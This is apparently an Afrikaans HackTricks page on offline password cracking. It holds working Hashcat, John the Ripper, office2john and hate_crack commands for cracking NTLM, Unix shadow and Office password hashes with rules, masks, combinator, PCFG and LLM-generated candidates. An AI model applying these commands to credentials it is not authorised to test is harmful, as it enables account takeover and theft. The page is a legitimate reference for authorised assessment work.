## Gereedskap

**Hash-voorbeelde:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### Hash-identifier

```bash
hash-identifier
> <HASH>
```

### Woordelyste

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Passwords**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### **Woordelys-genereringsnutsgoed**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor)**:** Gevorderde keyboard-walk-generator met konfigureerbare basissimbole, keymap en roetes.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### John mutation

Lees _**/etc/john/john.conf**_ en konfigureer dit

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### Hashcat-aanvalle

- **Woordelysaanval** (`-a 0`) met rules

**Hashcat** kom reeds met ’n **vouer wat rules bevat**, maar jy kan [**ander interessante rules hier vind**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### Verduidelik en profileer rule files

Hashcat-reëls voer opcodes van links na regs uit. Dit is maklik om verkeerd te lees wanneer bewerkings op posisie nul werk: `^e ^h ^t` voeg eers `e`, dan `h`, en dan `t` vooraan by, en verander dus `password` in `thepassword`. Substitusies is hooflettergevoelige greepvergelykings, dus doen ’n reël soos `sa@` niks aan ’n hoofletter-`A` nie. Toets onbekende reëls op verteenwoordigende basiswoorde in kleinletters, hoofletters en gemengde hoof- en kleinletters voordat jy GPU-tyd daaraan bestee.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) kan elke tussenliggende kandidaat wys en die opcode-verspreiding van ’n volledige reëllêer opsom. Statiese opcode-tellings wys of ’n lêer meestal karakters aanheg, vooraan byvoeg, vervang of afkap. Dit bewys nie dat ’n reël ’n wagwoord sal kraak nie, maar help om ’n reëlstel te kies wat by die waargenome wagwoordpatrone van die teikenpopulasie pas.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### Verminder oorbodige reëls met debug-logboeke

Hashcat se debug-modus teken reëltransformasies apart van gewone status- en resultaatuitvoer aan. Modus `4` skryf `baseword:rule:candidate`; modus `5` voeg die bronwoordelys by. Stel altyd `--debug-file` uitdruklik in. Anders open Hashcat `hashcat.debugfile` in sy profieldirectory, en vang omleiding van stdout die konsolestroom vas eerder as hierdie rekords. Debug-lêers word in byvoegmodus oopgemaak, dus verwyder of roteer ’n ou lêer voor ’n nuwe meting en beskerm dit, want dit bevat basewords en kandidate in gewone teks.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Gebruik `frequency` om reëls te vind wat die meeste toegepas word, `basewords` om die dekking van unieke invoere te meet, en `candidates` om unieke uitsette te tel. Rangskikking van kandidate is gewoonlik die beste beginpunt om te verklein, want ’n reël wat gereeld toegepas word, kan steeds baie invoere in duplikaatkandidate laat opgaan. Kopieer die reëls met die hoogste waarde na ’n kleiner lêer, voer dit weer teen die oorblywende hashes uit en vergelyk die verslae tussen lopies. Modus `5` wys ook of elke bronwoordelys nuttige basewords bydra; dwing ontleding af met `--debug-mode 4` of `--debug-mode 5` wanneer dubbelpunte in data outomatiese opsporing dubbelsinnig maak.<sup>[[6]](#references)[[9]](#references)</sup>

- **Wordlist combinator**-aanval

Dit is moontlik om **2 woordelyste in 1 te kombineer** met hashcat.\
As lys 1 die woord **"hello"** bevat het en die tweede lys 2 reëls met die woorde **"world"** en **"earth"** bevat het, sal die woorde `helloworld` en `helloearth` gegenereer word.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### Grammatika-gedrewe combinator attacks (geënkripteerde Office-voorbeeld)

’n Wagwoord kan lank wees en verskeie karakterklasse bevat, maar steeds ’n klein **effektiewe soekruimte** hê wanneer dit ’n bekende grammatika volg. Vir ’n geënkripteerde Office-dokument wat tydens ’n gemagtigde assessering verkry is, onttrek `office2john.py` die wagwoordverifikasierekord; dit maak plaaslike raaiwerk moontlik sonder aanlyn rekeningvergrendeling, beperking van pogings of MFA. Dit omseil nie die dokument se enkripsie nie.<sup>[[2]](#references)[[5]](#references)</sup>

Verwyder die lêernaamveld wat John vooraan plaas, sodat Hashcat net die verifieerder ontvang:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Kies `-m` op grond van die onttrekte voorvoegsel eerder as die lêeruitbreiding. Hashcat koppel `$office$*2007*`, `$office$*2010*` en `$office$*2013*` aan modusse `9400`, `9500` en `9600`; ouer `$oldoffice$0/$1`- en `$oldoffice$3/$4`-rekords gebruik onderskeidelik modusse `9700` en `9800`.<sup>[[3]](#references)</sup>

As inligting uit wagwoordhergebruik, beleide, wenke of mense wat die gebruiker ken ’n grammatika soos `<word><number><optional !><word>` onthul, maak die onafhanklik enumerateerbare voorvoegsel die linkerdictionary. Hierdie voorbeeld toets nommers van `0` tot `99`; vervang die reeks en transformasies met bewyse uit die assessering.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Hashcat attack mode `1` voeg elke reël van die regterwoordeboek by elke reël van die linkerwoordeboek, dus lewer lêers met `L` en `R` reëls `L × R` kandidate op voordat enige reëls toegepas word. Die volgende opdrag is spesifiek vir ’n `$oldoffice$3/$4`-rekord; verander die mode vir ander Office-formate.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Hierdie voorverwerkingspatroon kan op ander vanlyn verifieerbare formate toegepas word: lys slegs geloofwaardige hooflettervariante, datums, skeidingstekens, syfers of leestekens vir een komponent, en kombineer dit dan met die oorblywende komponent in plaas daarvan om die nominale volle lengte met brute-force te probeer.<sup>[[4]](#references)[[5]](#references)</sup>

- **Mask attack** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### Valideer `.hcmask`-lêers voor ’n uitvoering

’n Verkeerd geformateerde reël kan tussen geldige masks verlore raak, dus valideer die volledige lêer en die beraamde keyspace voordat jy die aanval begin. HashcatRosetta rapporteer die reël met die fout en gee ’n nie-nulstatus terug as enige mask ongeldig is, wat hierdie kontrole geskik maak vir scripts of CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Moenie masklêers met generiese CSV- of teksontleders normaliseer nie. Hashcat ondersteun pasgemaakte karakterstelle `?1` tot `?8`, hanteer `#` slegs as ’n kommentaar wanneer dit die eerste byte is, en verwyder backslash-ontsnappings in een pass voordat dit `?`-tokens interpreteer. Voorloopspasies voor `#` is dus maskdata, en escaping kan verander of ’n reeks letterlik is of ’n karakterstel-token.<sup>[[6]](#references)[[9]](#references)</sup>

- Wordlist + Mask (`-a 6`) / Mask + Wordlist (`-a 7`) attack

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### Hashcat-passe wat op die teiken afgestem is met hate_crack

[hate_crack](https://github.com/trustedsec/hate_crack) orkestreer plaaslike Hashcat-passe nadat jy ’n hash-lêer het en die Hashcat-modus ken. Hashcat self moet afsonderlik geïnstalleer word. Clone met submodules, voer `make` uit en begin dan ’n interaktiewe sessie; die voorbeeldmodus `1000` is NTLM, nie ’n universele verstekwaarde nie. Bestaande clones moet `git submodule update --init --recursive` uitvoer voordat hulle die PCFG- en PRINCE-LING-opsies gebruik.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Leer ’n grammatika uit herwonne plaintexts.** Voer aanvanklik ’n woordeboek-/reël-pas uit, en lei dan `pcfg_cracker` op plaintexts wat relevant is vir die teiken. Stel `pcfgRuleset` in `config.json` op die opgeleide reëlstel en kies PCFG (kieslys `20`) om waarskynlike strukture na Hashcat te stroom, of PRINCE-LING (`21`) om ’n grammatika-geleide PRINCE-basislys te bou. Beperk die twee genereerders met `pcfgMaxCandidates` en `pcfgPrinceLingMaxCandidates`; hate_crack lei nie die grammatika vir jou op nie. PCFG leer die waarskynlikheid van strukture soos ’n basiswoord plus syfers en simbole, anders as die vaste grammatika in die [kombineerder-voorbeeld](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Lei rules terug af vanaf bekende passwords.** Spoonman (menu `22`) neem ’n plaintext-corpus, insluitend die huidige sessie se nie-leë `.out`-lêer, en lei basewords met kleinletters plus Hashcat-rules af wat die waargenome passwords rekonstrueer. Dit rangskik rules volgens die aantal corpus-passwords wat hulle reproduseer. Begin met die vlak wat die top 50% dekking bied, en brei dit net uit as die bygevoegde keyspace geregverdig is; kombineer afgeleide basewords met ander relevante wordlists wanneer die ontbrekende stam, eerder as die mutasie, dekking beperk. Hashcat aanvaar hoogstens 31 funksies per rule, en sy posisie-alfabet spreek slegs indekse `0`–`35` aan; Spoonman gebruik ’n letterlike baseword en ’n no-op-rule wanneer ’n password nie geënkodeer kan word nie. Baie groot corpora kan sy begrensde geheuetellerlimiet bereik, dus lees die gerapporteerde dekking eerder as om volle rekonstruksie te aanvaar. Sien [Hashcat rule behavior](#explain-and-profile-rule-files) voordat jy die uitvoer onafhanklik hergebruik.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Kies ’n generator volgens die beskikbare bewyse.** OMEN (`13`) lei ’n karakteroorgangsmodel uit ’n password-lys af en lys kandidate in waarskynlikheidsvolgorde, begrens deur `omenMaxCandidates`. Markov brute force (`15`) kan eerder ’n `.hcstat2`-tabel uit die huidige `.out`-krake of ’n gekose lys bou en ’n inkrementele lengtereeks toets. Wanneer teikeninligting prosa eerder as passwords is, voer N-gram (`16`) ’n corpus, insluitend gzip-invoer, na `ngramX.bin`; die verstekgroepgrootte is drie. Dit is alternatiewe, nie drie kopieë van dieselfde kandidaatlys nie.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Brei slegs klein, geloofwaardige poele uit.** Permutation (`17`) herrangskik elke karakter in elke invoerwoord, dus lewer selfs een woord van agt karakters `8!` herrangskikkings. Combipow (`19`) lewer nie-leë subsetkombinasies uit ’n kort passphrase-woordpoel; `-s` voeg spasies in, en die nutsprogram verwerp meer as 63 invoerreëls. Combinator (`6`) kan verskeie wordlists met skeiers saamvoeg via `--sepFill`; gewone aaneenskakeling van twee lyste word hierbo deur die [native Hashcat combinator](#hashcat-attacks) gedek.<sup>[[13]](#references)[[14]](#references)</sup>

**Begroot terugvoeraanvalle.** Fingerprint (`5`) brei nuut gekraakte passwords iteratief uit met toenemende fragmentlengtes, eerder as om die hele corpus in elke rondte weer uit te brei; sy kombinasie-keyspace-drempel slaan ’n te groot `-a 1`-lopie oor. Hybrid (`7`) probeer goedkoper `?s?d`-versierings voordat dit breër `?a`-voorvoegsel-/agtervoegselmaskers probeer, met `hcatHybridMaxRuntime` wat die lopie beperk. Dit maak saak omdat die koste van ’n hybrid-lopie die wordlistgrootte vermenigvuldig met die maskerruimte is, dus kan ’n breë masker teen ’n groot lys die aanvanklike lopies ver oorskry.<sup>[[13]](#references)[[14]](#references)</sup>

**Genereer kandidate uit herwonne passwords met ’n plaaslike LLM.** Nadat ’n aanvanklike lopie ’n nie-leë `<hashfile>.out` opgelewer het, kan hate_crack se LLM-aanval (hoofkieslys `12`, **Cracked passwords**-subkieslys `3`) teikenspesifieke basewords, jare, agtervoegsels en hooflettergebruik aflei en dan nuwe kandidate na Hashcat stuur. Klein corpora kan herwonne plaintexts in die modelprompt insluit; groter corpora word eerder tot statistieke opgesom. Dit veralgemeen waargenome konvensies, eerder as om net die vaste [rules](#explain-and-profile-rule-files) of [masks](#hashcat-attacks) hierbo weer te speel.<sup>[[13]](#references)[[14]](#references)</sup>

Stel ’n reeds beskikbare plaaslike Ollama-model in hate_crack se `.env` op; dit laai nie die model outomaties af nie. `OLLAMA_NO_CLOUD=true` verwerp wolk-gemerkte modelle en eksterne eindpuntadresse. ’n localhost-eindpunt alleen is nie genoeg nie: Ollama kan ’n `-cloud`-model op afstand deur ’n proxy stuur, en prompts kan herwonne plaintexts of corpus-statistieke bevat. Hierdie instelling laat steeds private-netwerk-eindpunte toe en kan nie ’n vervoerproxy uitsluit nie; verifieer dus die afleidingsroete voordat jy kliëntdata stuur.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Vergelyk die kandidaatopbrengs met goedkoper reël-, masker- en teikengeoefende lopies voordat jy ’n groter begroting toewys. Die model genereer raaiskote; Hashcat toets hulle steeds teen die hashes.<sup>[[13]](#references)[[14]](#references)</sup>

#### Hashcat modes

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Kraak van Linux-hashes - /etc/shadow-lêer

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Windows Hashes kraak

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Kraak van algemene toepassings-hashes

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Binne GoBruteforcer: KI-gegenereerde bedienerstandaardinstellings, swak wagwoorde en kripto-gefokusde veldtogte](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [John the Ripper: `office2john.py`](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Hashcat-voorbeeld-hashes en Microsoft Office-modusse](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Hashcat-kombineerderaanval](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Boedelbeplanning vir aanmeldbewyse](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [HashcatRosetta-bewaarplek](https://github.com/bandrel/HashcatRosetta)
- [7] [Hashcat se implementering van ontfoutingslêers](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Hashcat-opdragreël-hulp](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: Die Rosetta-steen van wagwoordkraking lees](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [PCFG Cracker-bewaarplek en gebruik](https://github.com/lakiw/pcfg_cracker)
- [11] [OMEN-bewaarplek en gebruikersgids](https://github.com/RUB-SysSec/OMEN)
- [12] [Spoonman se oorspronklike kwessie en ontwerp vir reëlafleiding](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [hate_crack-bewaarplek en dokumentasie oor aanvalle](https://github.com/trustedsec/hate_crack)
- [14] [Wat is nuut in hate_crack sedert 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [hate_crack se LLM-bestemmingsbeleid](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [Gebruik van bkcrack](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [bkcrack-tutoriaal oor bekende gewone teks](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
{{#include ../banners/hacktricks-training.md}}
